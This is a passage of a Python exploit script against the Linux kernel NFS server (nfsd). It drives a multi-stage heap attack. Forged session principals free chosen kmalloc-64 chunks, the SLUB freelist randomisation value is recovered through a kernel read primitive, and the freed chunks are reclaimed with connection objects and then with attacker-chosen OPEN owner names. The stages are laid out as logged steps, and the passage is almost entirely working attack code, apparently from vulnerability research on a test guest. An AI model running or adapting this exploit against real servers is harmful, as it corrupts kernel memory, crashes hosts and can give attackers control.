        plan = self.forge_principals(veh, principals, "S2F")
        if not all(w['ok'] for w in plan):
            raise RuntimeError("forge verification failed")
        touched = set(w['dst_idx'] for w in plan) | set(w['src_idx'] for w in plan)
        for i, f in enumerate(veh['facts']):
            if i in touched:
                continue
            sl = self.slot(f['addr'])
            if sl['uid'] != veh['uid_base'] + i:
                L("S2F| [!] slot[%d]@%#x uid=%#x (expected %d)"
                  % (i, f['addr'], sl['uid'], veh['uid_base'] + i))
                self.rep['deviations'].append("F slot %d clobbered" % i)
        if not self.safe_check(veh, "S2F", touched):
            raise RuntimeError("unsafe to destroy the vehicle")
        L("S2F| free order = ascending destination index = descending address: %s"
          % " ".join("%#x" % w['principal'] for w in plan))
        self.prepare_s3()
        self.slab.forget()
        self.fill_cpu_slab("S2F")
        before = {g: self.kread(g, CHUNK) for g in G}
        st = self.destroy(veh['sid'])
        L("S2F| DESTROY F -> %s" % ("none" if st is None else st))
        time.sleep(0.2)
        after = {g: self.kread(g, CHUNK) for g in G}
        self.decode_chain(G, before, after)
        self.F = veh
        self.rep['stage'][2] = dict(
            sid=veh['sid'].hex(), destroyed=st, slots=len(veh['facts']),
            pairs=len(veh['cand']), G=["%#x" % g for g in G],
            plan=[dict(dst="%#x" % w['dst_addr'], dst_idx=w['dst_idx'],
                       src="%#x" % w['src_addr'], src_idx=w['src_idx'],
                       principal="%#x" % w['principal']) for w in plan])

    def decode_chain(self, G, before, after):
        L = self.log
        img = {}
        for g in G:
            b, a2 = before.get(g), after.get(g)
            if b is None or a2 is None:
                continue
            ch = [i for i in range(CHUNK) if b[i] != a2[i]]
            img[g] = (ch, a2)
            L("S2F| kfree(%#x): %d bytes changed%s"
              % (g, len(ch), "" if not ch else " at %s" %
                 (ch if len(ch) <= 10 else "%d..%d" % (ch[0], ch[-1]))))
        cand = [0x00, 0x08, 0x10, 0x18, 0x20, 0x28, 0x30, 0x38]
        off = next((c for c in cand
                    if sum(1 for ch, _ in img.values() if any(c <= i < c + 8 for i in ch))
                    >= max(1, len(img) - 1)), None)
        if off is None:
            L("S2F| freepointer offset not determined")
            return
        L("S2F| SLUB freepointer offset in kmalloc-64 = %#x" % off)
        rnds = []
        for i in range(len(G) - 1):
            a0, a1 = G[i], G[i + 1]
            if a0 not in img or a1 not in img:
                continue
            s0, s1 = kl(img[a0][1], off), kl(img[a1][1], off)
            r0 = s0 ^ a1 ^ swab(a0 + off)
            if i + 2 < len(G):
                r1 = s1 ^ G[i + 2] ^ swab(a1 + off)
                L("S2F| chain %#x -> %#x stored=%#x random'=%#x ; next link "
                  "random''=%#x match=%s" % (a0, a1, s0, r0, r1, r0 == r1))
            else:
                L("S2F| chain %#x -> %#x stored=%#x random'=%#x (last link)"
                  % (a0, a1, s0, r0))
            rnds.append(r0)
        if rnds:
            ok = all(r == rnds[0] for r in rnds)
            L("S2F| s->random=%#x ; encoded chain G0->G1->.. consistent: %s"
              % (rnds[0], ok))
            self.rep['stage']['s_random'] = "%#x" % rnds[0]
            self.rep['stage']['chain_ok'] = ok

    def prepare_s3(self):
        """Create + warm the stage-3 socket *before* the frees, so that the
        xprt setup of a new connection cannot consume the freed chunks."""
        self.s3 = self.new_sock()
        ok = self.nullproc(self.s3)
        self.log("S3| fresh socket opened and warmed (NULLPROC ok=%s) before the frees" % ok)

    # --------------------------------------------------------------- stage 3
    def stage3(self):
        """K CREATE_SESSIONs on ONE fresh socket -> K nfsd4_conn chunks.

        SLUB hands out a page's objects LIFO from that page's own freelist, so
        once the allocator picks the freed group_info page the eight chunks
        must come back in ascending order.  Which slab the allocator picks is
        not under our control, so we simply allocate enough conns (--conns)
        for the page to be picked and then report the exact mapping.
        """
        L = self.log
        G = self.G
        self.slab.forget()
        pre = self.page_images("kmalloc-64")
        s3 = self.s3
        sids, t0 = [], time.time()
        for i in range(self.a.conns):
            sid, _ = self.create_session(s3, 1)
            sids.append(sid)
        L("S3| %d CREATE_SESSIONs in %.2fs on one socket (one conn each)"
          % (len(sids), time.time() - t0))
        self.s3sids = sids
        sidmap = {bytes(sid): i for i, sid in enumerate(sids)}

        def sess_ix(addr):
            try:
                hdr = self.kread(addr, 0x80)
            except ValueError:
                return None
            for sid, ix in sidmap.items():
                if sid in hdr:
                    return ix
            return None

        # locate the session object of every session (needed for stage 5 and
        # for the conn -> creation order mapping)
        self.s3slot0 = None
        ses_of = {}
        self.slab.forget()
        pages = self.slab.pages("kmalloc-192")
        L("S3| indexing %d kmalloc-192 slab pages for %d sessionids"
          % (len(pages), len(sidmap)))
        for pfn, va in pages:
            img = self.kread(va, 4032)
            for off in range(0, 4032, 192):
                hdr = img[off:off + 0x80]
                for sid, ix in sidmap.items():
                    if sid in hdr:
                        ses_of[ix] = va + off
        L("S3| found %d/%d session objects" % (len(ses_of), len(sids)))
        for ix in sorted(ses_of)[:2]:
            slots = struct.unpack_from("<Q", self.kread(ses_of[ix] + SE_SLOTS, 8), 0)[0]
            L("S3| session#%d @ %#x slot0=%#x" % (ix, ses_of[ix], slots))
            if ix == 0:
                self.s3slot0 = slots
        self.conn_map, self.conn_idx = {}, {}
        for k, g in enumerate(G):
            c = self.conn(g)
            self.conn_map[g] = c
            ci = sess_ix(c['ses']) if c else None
            self.conn_idx[g] = ci
            L("S3| G%d=%#x -> %s" % (k, g, ("CONN xprt=%#x session=%#x cb=%#x "
                                            "flags=%d creation#%s"
                                            % (c['xp'], c['ses'], c['cb'], c['flags'], ci))
                                     if c else "NOT A CONN"))
        page = G[0] & ~0xfff
        found = []
        for c in range(64):
            cc = self.conn(page + c * CHUNK)
            if cc:
                found.append((page + c * CHUNK, sess_ix(cc['ses']), cc))
        L("S3| page %#x: %d/64 chunks are conns" % (page, len(found)))
        for addr, ci, cc in found:
            L("S3|   %#x creation#%s xprt=%#x session=%#x cb=%#x flags=%d"
              % (addr, ci, cc['xp'], cc['ses'], cc['cb'], cc['flags']))
        got = [(a, self.conn_idx.get(a)) for a, _, _ in found if a in G]
        asc = sorted(got)
        order_ok = bool(got) and got == asc and all(
            ci is not None for _, ci in got) and \
            [ci for _, ci in got] == sorted(ci for _, ci in got)
        L("S3| our chunks that became conns: %s"
          % ", ".join("%#x(creation#%s)" % (a, ci) for a, ci in got))
        L("S3| ascending address order == creation order: %s"
          % order_ok)
        if not order_ok:
            self.rep['deviations'].append("stage3 conn order/coverage")
        post = self.page_images("kmalloc-64")
        diff = self.diff_pages(pre, post)
        L("S3| kmalloc-64 chunks changed while %d conns were allocated: %d"
          % (len(sids), len(diff)))
        extra = [a for a in diff if a not in set(g for g in G)]
        L("S3| changed chunks not in our run: %d %s"
          % (len(extra), ", ".join("%#x" % a for a in extra[:10])))
        self.rep['stage'][3] = dict(
            conns=[dict(addr="%#x" % g, creation=self.conn_idx.get(g),
                        is_conn=bool(self.conn_map[g])) for g in G],
            page="%#x" % page, page_conns=len(found), order_ok=bool(order_ok),
            requested=len(sids), changed_chunks=len(diff),
            run_conns=[["%#x" % a, ci] for a, ci in got])
        self.s3_found = found

    def cpu_slab(self, cache="kmalloc-64"):
        """(va, inuse, objects) of the frozen (per-CPU) slab of a cache."""
        out = []
        for pfn, va in self.slab.pages(cache):
            hdr = self.kread(self.slab.vmemmap + pfn * 64, 64)
            u = struct.unpack_from("<I", hdr, 0x28)[0]
            inuse, objects, frozen = u & 0xFFFF, (u >> 16) & 0x7FFF, (u >> 31) & 1
            out.append((va, inuse, objects, frozen))
        return out

    def fill_cpu_slab(self, tag="FILL"):
        """Allocate exactly the free objects of the per-CPU kmalloc-64 slab so
        that the *next* allocation has to pull a fresh slab (ours)."""
        L = self.log
        info = self.cpu_slab()
        froz = [x for x in info if x[3]]
        L("%s| kmalloc-64: %d slab pages, frozen (per-CPU) = %s"
          % (tag, len(info), [(hex(v), i, o) for v, i, o, f in froz]))
        if not froz:
            return 0
        va, inuse, objects = froz[0][0], froz[0][1], froz[0][2]
        need = max(0, objects - inuse)
        L("%s| per-CPU slab %#x holds %d/%d objects -> allocating %d filler conns"
          % (tag, va, inuse, objects, need))
        if need:
            fill = self.new_sock()
            self.nullproc(fill)
            made = 0
            for i in range(need):
                try:
                    self.create_session(fill, 1)
                    made += 1
                except RuntimeError as e:
                    L("%s| filler stopped at %d: %s" % (tag, i, e))
                    break
            self.slab.forget()
            L("%s| allocated %d filler conns; per-CPU slab now %s"
              % (tag, made, [(hex(v), i, o) for v, i, o, f in self.cpu_slab() if f]))
        return need

    def page_images(self, cache):
        out = {}
        for pfn, va in self.slab.pages(cache):
            out[va] = self.kread(va, 4096)
        return out

    @staticmethod
    def diff_pages(a, b):
        out = []
        for va in set(a) & set(b):
            x, y = a[va], b[va]
            for c in range(64):
                o = c * CHUNK
                if x[o:o + CHUNK] != y[o:o + CHUNK]:
                    out.append(va + o)
        return sorted(out)

    # --------------------------------------------------------------- stage 4
    def stage4(self):
        L = self.log
        G = self.G
        first = next((c for g, c in sorted(self.conn_map.items()) if c), None)
        if not first:
            raise RuntimeError("no conn to walk")
        xp, head = first['xp'], first['xp'] + XPT_USERS
        L("S4| xprt=%#x ; xpt_users head @ %#x" % (xp, head))
        h = self.kread(head, 16)
        L("S4| head.next=%#x head.prev=%#x" % (kl(h, 0), kl(h, 8)))
        seq, cur, guard = [], kl(h, 0), 0
        while cur != head and guard < 256:
            guard += 1
            if not canon(cur):
                seq.append((cur, 0, 0, 0, "non-canonical next"))
                break
            try:
                u = self.kread(cur, 0x18)
            except ValueError:
                seq.append((cur, 0, 0, 0, "unreadable"))
                break
            seq.append((cur, kl(u, 0), kl(u, 8), kl(u, 0x10), None))
            cur = kl(u, 0)
        for i, (u, nx, pv, cb, err) in enumerate(seq):
            if err:
                L("S4|   [%d] %#x %s" % (i, u, err))
            else:
                L("S4|   [%d] xpt_user=%#x conn=%#x next=%#x prev=%#x cb=%#x"
                  % (i, u, u - 0x18, nx, pv, cb))
        addrs = [u - 0x18 for u, *_ in seq if canon(u)]
        asc = sorted(addrs)
        L("S4| xpt_users order: %s" % " ".join("%#x" % a for a in addrs))
        L("S4| -> %s address order; creation order was %s"
          % ("DESCENDING" if addrs == asc[::-1] else
             ("ASCENDING" if addrs == asc else "MIXED"),
             " ".join("%#x" % g for g in G)))
        ses_ok, ses_tot = 0, 0
        for g, c in sorted(self.conn_map.items()):
            if not c:
                continue
            ses_tot += 1
            ses = c['ses']
            hh = self.kread(ses + SE_CONNS, 16)
            ch = self.kread(g, 16)
            n_off, p_off = kl(hh, 0) - ses, kl(hh, 8) - ses
            good = (n_off == p_off == SE_CONNS and kl(ch, 0) == ses + SE_CONNS
                    and kl(ch, 8) == ses + SE_CONNS)
            ses_ok += good
            L("S4|   conn %#x: se_conns.next=ses+%#x prev=ses+%#x ; "
              "cn_persession=%#x/%#x %s"
              % (g, n_off, p_off, kl(ch, 0), kl(ch, 8),
                 "self-linked OK" if good else "MISMATCH"))
        L("S4| %d/%d conns correctly linked in their session's se_conns"
          % (ses_ok, ses_tot))
        self.rep['stage'][4] = dict(
            xprt="%#x" % xp, list_order=["%#x" % a for a in addrs],
            head_next="%#x" % kl(h, 0), head_prev="%#x" % kl(h, 8),
            ascending=addrs == asc, descending=addrs == asc[::-1], se_conns_ok=ses_ok)

    # --------------------------------------------------------------- stage 5
    def stage5(self):
        """Free 3 conns in DESCENDING address order, then reclaim them with
        64-byte OPEN owner names.

        LIFO: the last kfree (lowest address) is the first allocation, so the
        ascending-address targets must be reclaimed by ascending OPEN index.
        Which slab the allocator picks is again out of our hands, so we send
        --opens OPENs with unique 64-byte names and report the exact mapping.
        """
        L = self.log
        conns = sorted([(g, c) for g, c in self.conn_map.items() if c])
        if len(conns) < 4:
            raise RuntimeError("need 4 conns, have %d" % len(conns))
        tgt = [conns[1][0], conns[2][0], conns[3][0]]
        L("S5| targets (2nd/3rd/4th conn by address): %s"
          % " ".join("%#x" % t for t in tgt))
        free_order = sorted(tgt, reverse=True)
        L("S5| kfree order (descending address): %s ; expected reclaim order: %s"
          % (" ".join("%#x" % t for t in free_order),
             " ".join("%#x" % t for t in sorted(tgt))))
        nopen = self.a.opens
        names = []
        for i in range(nopen):
            base = b"RC%03d-" % i
            nm = (base + (b"%02x" % (0xA0 + i % 16)) * 64)[:64]
            names.append(bytes(nm))
        L("S5| %d unique 64-byte owner names, e.g. %r ... %r"
          % (nopen, names[0][:20], names[-1][:20]))
        veh = self.build_vehicle("S5F", 3000)
        plan = self.forge_principals(veh, free_order, "S5F")
        touched = set(w['dst_idx'] for w in plan) | set(w['src_idx'] for w in plan)
        if not self.safe_check(veh, "S5F", touched):
            raise RuntimeError("unsafe to destroy vehicle 2")
        self.slab.forget()
        pre = {g: self.kread(g, CHUNK) for g in tgt}
        pre_all = self.page_images("kmalloc-64")
        st = self.destroy(veh['sid'])
        L("S5F| DESTROY -> %s" % ("none" if st is None else st))
        post = {g: self.kread(g, CHUNK) for g in tgt}
        for g in tgt:
            ch = [i for i in range(CHUNK) if pre[g][i] != post[g][i]]
            L("S5F| kfree(%#x): changed bytes at %s (freepointer @0x20 => freed)"
              % (g, ch if len(ch) <= 10 else "%d..%d" % (ch[0], ch[-1])))
        # 3 OPENs on the stage-3 socket: no new conn, one name chunk each
        sid0 = self.s3sids[0]
        sq = self.slot(self.s3slot0)['seqid'] + 1
        L("S5| OPENs on the stage-3 socket (session#0 slot0 seqid -> %d)" % sq)
        okopen = 0
        for i in range(nopen):
            st = self.open_call(self.s3, sid0, sq, names[i])
            okopen += (st == 0)
            if st != 0:
                L("S5| OPEN#%d st=%s" % (i, st))
                break
            sq += 1
        L("S5| %d/%d OPENs accepted (each allocates one 64-byte name chunk)"
          % (okopen, nopen))
        self.slab.forget()
        after = self.page_images("kmalloc-64")
        hits = []
        for va in sorted(after):
            img = after[va]
            for c in range(64):
                o = c * CHUNK
                try:
                    k = names.index(img[o:o + CHUNK])
                except ValueError:
                    continue
                hits.append((va + o, k))
        hits.sort()
        L("S5| %d chunks now hold one of our owner names" % len(hits))
        got = dict(hits)
        L("S5| name assignment: %s"
          % ", ".join("%#x->name%d" % (a, k) for a, k in hits[:20]))
        exp = sorted(tgt)
        seq = [(t, got.get(t)) for t in exp]
        L("S5| the three freed conn chunks: %s"
          % " ".join("%#x->%s" % (t, "name%d" % k if k is not None else "NOT RECLAIMED")
                     for t, k in seq))
        ok = all(k is not None for _, k in seq) and \
            [k for _, k in seq] == sorted(k for _, k in seq) and \
            max(k for _, k in seq) - min(k for _, k in seq) == 2
        L("S5| ascending address => ascending (and consecutive) OPEN index: %s"
          % ok)
        if not ok:
            self.rep['deviations'].append("stage5 sentinel assignment: %r" % (seq,))
        extra = [a for a, k in hits if a not in tgt]
        L("S5| name chunks outside the three targets: %d %s"
          % (len(extra), ", ".join("%#x" % a for a in extra[:8])))
        ch2 = self.diff_pages(pre_all, after)
        L("S5| kmalloc-64 chunks changed while the OPENs ran: %d"
          % len(ch2))
        self.rep['stage'][5] = dict(
            targets=["%#x" % t for t in tgt], free_order=["%#x" % t for t in free_order],
            hits=[["%#x" % a, k] for a, k in hits[:24]], ok=bool(ok),
            target_names=[["%#x" % t, k] for t, k in seq],
            extra=["%#x" % a for a in extra[:8]], opens=okopen,
            name_chunks=len(hits))
        for g in tgt:
            self.hexdump(g, CHUNK, "target %#x" % g)

    # --------------------------------------------------------------- stage 6
    def stage6(self):
        L = self.log
        try:
            d = subprocess.run(["dmesg"], capture_output=True, text=True,
                               timeout=25).stdout.splitlines()
        except Exception as e:
            d = ["dmesg failed: %r" % e]
        L("S6| dmesg tail:")
        for line in d[-10:]:
            L("S6|   %s" % line)
        bad = [l for l in d[-400:] if any(k in l for k in
                                         ("BUG", "Oops", "general protection",
                                          "SLUB", "RIP:", "WARNING", "Call Trace"))]
        L("S6| suspicious lines in the last 400 log lines: %d" % len(bad))
        for l in bad[-8:]:
            L("S6|   %s" % l)
        coh = [(("%#x" % g), bool(c), bool(self.conn(g)))
               for g, c in sorted(self.conn_map.items())]
        L("S6| conn parse-back (was/is): %s" % coh)
        self.rep['stage'][6] = dict(dmesg_tail=d[-10:], suspicious=bad[-8:],
                                    conn_parseback=coh)

    # ------------------------------------------------------------------ main
    def run(self):
        t0 = time.time()
        try:
            self.stage0()
            if self.a.stage >= 1:
                self.stage1()
            if self.a.stage >= 2:
                self.stage2()
            if self.a.stage >= 3:
                self.stage3()
            if self.a.stage >= 4:
                self.stage4()
            if self.a.stage >= 5:
                self.stage5()
            if self.a.stage >= 6:
                self.stage6()
        except Exception as e:
            self.log("[!] ABORT: %r" % (e,))
            import traceback
            traceback.print_exc()
            self.rep['error'] = repr(e)
            try:
                self.stage6()
            except Exception:
                pass
        self.rep['elapsed'] = round(time.time() - t0, 1)
        with open(self.a.json, "w") as fh:
            json.dump(self.rep, fh, indent=1)
        self.log("[*] done in %.1fs, %d sockets still open, report %s"
                 % (time.time() - t0, len(self.socks), self.a.json))
        if self.a.hold:
            # keep the sockets (and therefore the corrupted xpt_users lists)
            # alive: closing them calls svc_delete_xprt -> call_xpt_users ->
            # nfsd4_conn_lost on the reclaimed chunks, which hangs this guest.
            self.log("[*] holding %ds with all sockets open (ctrl-c to stop)"
                     % self.a.hold)
            try:
                self.log.fh.flush()
                os.fsync(self.log.fh.fileno())
            except Exception:
                pass
            time.sleep(self.a.hold)
        return 0 if not self.rep.get('error') else 1


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host")
    ap.add_argument("port", nargs="?", type=int, default=2049)
    ap.add_argument("--stage", type=int, default=6)
    ap.add_argument("--drain", type=int, default=500)
    ap.add_argument("--slots", type=int, default=F.NSLOTS)
    ap.add_argument("--nfree", type=int, default=8)
    ap.add_argument("--conns", type=int, default=192)
    ap.add_argument("--opens", type=int, default=48)
    ap.add_argument("--hold", type=int, default=0)
    ap.add_argument("--datalen", type=int, default=4096)
    ap.add_argument("--uid1", type=int, default=1000)
    ap.add_argument("--pick-top", action="store_true", default=True)
    ap.add_argument("--no-pick-top", dest="pick_top", action="store_false")
    ap.add_argument("--log", default=os.path.join(HERE, "inst2-reclaim.log"))
    ap.add_argument("--json", default=os.path.join(HERE, "reclaim_report.json"))
    a = ap.parse_args()
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:
        pass
    return Exp(a).run()


if __name__ == "__main__":
    sys.exit(main())
